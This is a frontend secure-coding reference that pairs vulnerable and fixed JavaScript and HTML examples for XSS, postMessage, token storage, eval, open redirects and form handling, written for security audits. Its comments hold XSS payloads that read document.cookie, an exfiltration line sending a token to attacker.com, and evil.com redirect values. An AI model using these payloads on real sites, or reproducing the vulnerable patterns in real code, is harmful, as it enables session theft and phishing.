<!-- SPDX-License-Identifier: CC-BY-SA-4.0 -->
<!-- SPDX-FileCopyrightText: Lufox Digital GmbH -->

# Frontend Security — Code Examples

Vulnerable/secure examples for `frontend-security.md`. Open when writing a
finding or a fix; the audit criteria and detection patterns live in the main
reference.

## DOM-Based XSS

```javascript
// VULNERABLE: innerHTML with location.hash
// URL: https://example.com/#<img src=x onerror=alert(document.cookie)>
document.getElementById('output').innerHTML =
  decodeURIComponent(location.hash.substring(1));

// VULNERABLE: document.write with location.search
const params = new URLSearchParams(location.search);
document.write('<h1>Hello, ' + params.get('name') + '</h1>');

// VULNERABLE: eval with location.hash — /#alert(document.cookie)
eval(location.hash.substring(1));

// VULNERABLE: setTimeout string from input; ?action=");alert(document.cookie);//
const action = new URLSearchParams(location.search).get('action');
setTimeout('handleAction("' + action + '")', 1000);

// VULNERABLE: jQuery .html() / outerHTML with user input
$('#content').html(location.hash.substring(1));
document.getElementById('widget').outerHTML =
  new URLSearchParams(location.search).get('tpl');
```

```javascript
// SECURE: textContent, DOM APIs, function references, jQuery .text()
document.getElementById('output').textContent =
  decodeURIComponent(location.hash.substring(1));

const heading = document.createElement('h1');
heading.textContent = 'Hello, ' + params.get('name');
document.body.appendChild(heading);

setTimeout(() => handleAction(action), 1000);
$('#content').text(location.hash.substring(1));

// SECURE: DOMPurify only where HTML rendering is required
import DOMPurify from 'dompurify';
document.getElementById('output').innerHTML =
  DOMPurify.sanitize(decodeURIComponent(location.hash.substring(1)));

// SECURE: assign a validated URL via the property, not an HTML string —
// a scheme-allowlisted href can still contain " ' ` unescaped in the host
const link = document.createElement('a');
link.href = url.href;
link.textContent = label;
container.appendChild(link);
```

## Subresource Integrity

```bash
# sha384 (default); also sha256/sha512
cat library.js | openssl dgst -sha384 -binary | openssl base64 -A
shasum -a 256 library.js | awk '{print $1}' | xxd -r -p | base64
npx ssri library.js        # or srihash.org
```

```html
<!-- VULNERABLE: no integrity check; a CDN compromise serves malicious code -->
<script src="https://cdn.example.com/jquery-3.7.1.min.js"></script>

<!-- SECURE: hash verified before execution; crossorigin is required -->
<script src="https://cdn.example.com/jquery-3.7.1.min.js"
  integrity="sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/uxy9rx7HNQlGYl1kPzQho1wx4JwY8wC"
  crossorigin="anonymous"></script>
<link rel="stylesheet" href="https://cdn.example.com/bootstrap-5.3.0.min.css"
  integrity="sha384-T3c6CoIi6uLrA9TneNEoa7RxnatzjcDSCmG1MXxSR1GAsXEV/Dwwykc2MPK8M2HN"
  crossorigin="anonymous">
<!-- Multiple algorithms allowed: integrity="sha256-... sha384-..." -->
```

## postMessage

```javascript
// VULNERABLE: no origin check; any window can send this
window.addEventListener('message', (event) => {
  document.getElementById('output').innerHTML = event.data;
});
// Attacker: iframe the page, then
// target.postMessage('<img src=x onerror=alert(document.cookie)>', '*');

// VULNERABLE: wildcard targetOrigin — if the child navigates away,
// the secret goes to whoever is there now
childFrame.postMessage({ token: 'secret-session-token' }, '*');

// VULNERABLE: structured clone delivers unexpected types (Blob,
// ArrayBuffer, File, MessagePort); assuming a string invites type confusion
window.addEventListener('message', (event) => {
  if (event.origin !== 'https://trusted.com') return;
  eval('config = ' + event.data);
});
```

```javascript
// SECURE: origin allowlist + shape validation + safe sink
window.addEventListener('message', (event) => {
  const allowedOrigins = ['https://trusted-partner.com', 'https://app.example.com'];
  if (!allowedOrigins.includes(event.origin)) return;
  if (typeof event.data !== 'string') return;
  document.getElementById('output').textContent = event.data;
});

// SECURE: explicit targetOrigin, delivered only to that origin
childFrame.postMessage({ action: 'updateSettings', theme: 'dark' },
  'https://trusted-child.example.com');
```

## Client-Side Storage

```javascript
// VULNERABLE: tokens/PII readable by any script on the origin;
// one XSS steals them: new Image().src = 'https://attacker.com/?t=' + token
localStorage.setItem('auth_token', response.jwt);
localStorage.setItem('refresh_token', response.refreshToken);
sessionStorage.setItem('user_ssn', user.ssn);
sessionStorage.setItem('credit_card', user.cardNumber);

// SECURE: server sets the token; JavaScript cannot read it
// Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=Strict; Path=/
fetch('/api/data', { credentials: 'include' });

// SECURE: non-sensitive preferences only
localStorage.setItem('theme', 'dark');
localStorage.setItem('language', 'en');
localStorage.setItem('sidebar_collapsed', 'true');

// SECURE: sensitive state server-side, fetched per need
// (not localStorage cart_total / discount_code)
fetch('/api/cart', { credentials: 'include' })
  .then(r => r.json()).then(cart => renderCart(cart));
```

## Dynamic Code Execution

```javascript
// VULNERABLE: eval / Function / template construction from input
eval(new URLSearchParams(location.search).get('calc'));
new Function('a', 'b', 'return a ' + operation + ' b')(2, 3);
eval('`Hello, ${name}!`');  // name: ${constructor.constructor('return this')()...}
new Function('data', 'return `' + userTemplate + '`')({ name: 'Alice' });
```

```javascript
// SECURE: safe math parser instead of eval (mathjs, expr-eval, ...)
import { evaluate } from 'mathjs';
try {
  document.getElementById('result').textContent =
    String(evaluate(new URLSearchParams(location.search).get('calc')));
} catch {
  document.getElementById('result').textContent = 'Invalid expression';
}

// SECURE: operation allowlist instead of dynamic code
const OPERATIONS = {
  add: (a, b) => a + b, subtract: (a, b) => a - b,
  multiply: (a, b) => a * b, divide: (a, b) => (b !== 0 ? a / b : NaN),
};
if (operation in OPERATIONS) OPERATIONS[operation](2, 3);

// SECURE: timers always take functions
setTimeout(() => handleAction(sanitizedInput), 1000);
setInterval(() => pollServer(), 5000);
```

## Open Redirects

```javascript
// VULNERABLE: ?redirect=https://evil.com/phishing or javascript:alert(...)
window.location.href = new URLSearchParams(location.search).get('redirect');
window.location.assign(new URLSearchParams(location.search).get('next'));
window.location.replace(new URLSearchParams(location.search).get('return'));
```
```html
<!-- VULNERABLE: user input rendered into meta refresh -->
<meta http-equiv="refresh" content="0;url=USER_INPUT_HERE">
```

```javascript
// INSECURE validation: startsWith('/') passes //evil.com;
// includes('example.com') passes evil.com/example.com, example.com.evil.com

// SECURE: parse, allowlist scheme + origin, fall back to '/'
function safeRedirect(userUrl, allowedOrigins) {
  try {
    const parsed = new URL(userUrl, window.location.origin);
    if (!['http:', 'https:'].includes(parsed.protocol)) return '/';
    if (!allowedOrigins.includes(parsed.origin)) return '/';
    return parsed.href;
  } catch { return '/'; }
}

// SECURE: same-origin only. Return parsed.href, never a path:
// '/.//evil.com' has path '//evil.com', and blob: URLs carry the page origin.
function safeRelativeRedirect(userPath) {
  try {
    const parsed = new URL(userPath, window.location.origin);
    if (parsed.origin !== window.location.origin) return '/';
    if (!['http:', 'https:'].includes(parsed.protocol)) return '/';
    return parsed.href;
  } catch { return '/'; }
}
```

## Password Forms Submitted as GET

```html
<!-- VULNERABLE: no method, so a native submit is a GET with passwords in the URL -->
<form id="change-password">
  <input name="username" autocomplete="username">
  <input type="password" name="current_password">
  <input type="password" name="new_password">
  <button type="submit">Change password</button>
</form>
<script type="module" src="/js/app.js"></script> <!-- preventDefault + POST JSON -->

<!-- SECURE: POST, and unusable until the handler exists.
     autocomplete="off": Firefox otherwise restores the enabled state on reload -->
<form id="change-password" method="post">
  <noscript><p>This form requires JavaScript.</p></noscript>
  <input name="username" autocomplete="username">
  <input type="password" name="current_password">
  <input type="password" name="new_password">
  <button type="submit" disabled autocomplete="off">Change password</button>
</form>
```

```javascript
// Register the handler first, then enable the button.
const form = document.getElementById('change-password');
form.addEventListener('submit', (event) => {
  event.preventDefault();
  // fetch('/api/...', { method: 'POST', body: JSON.stringify(...) })
});
form.querySelector('button[type="submit"]').disabled = false;
```
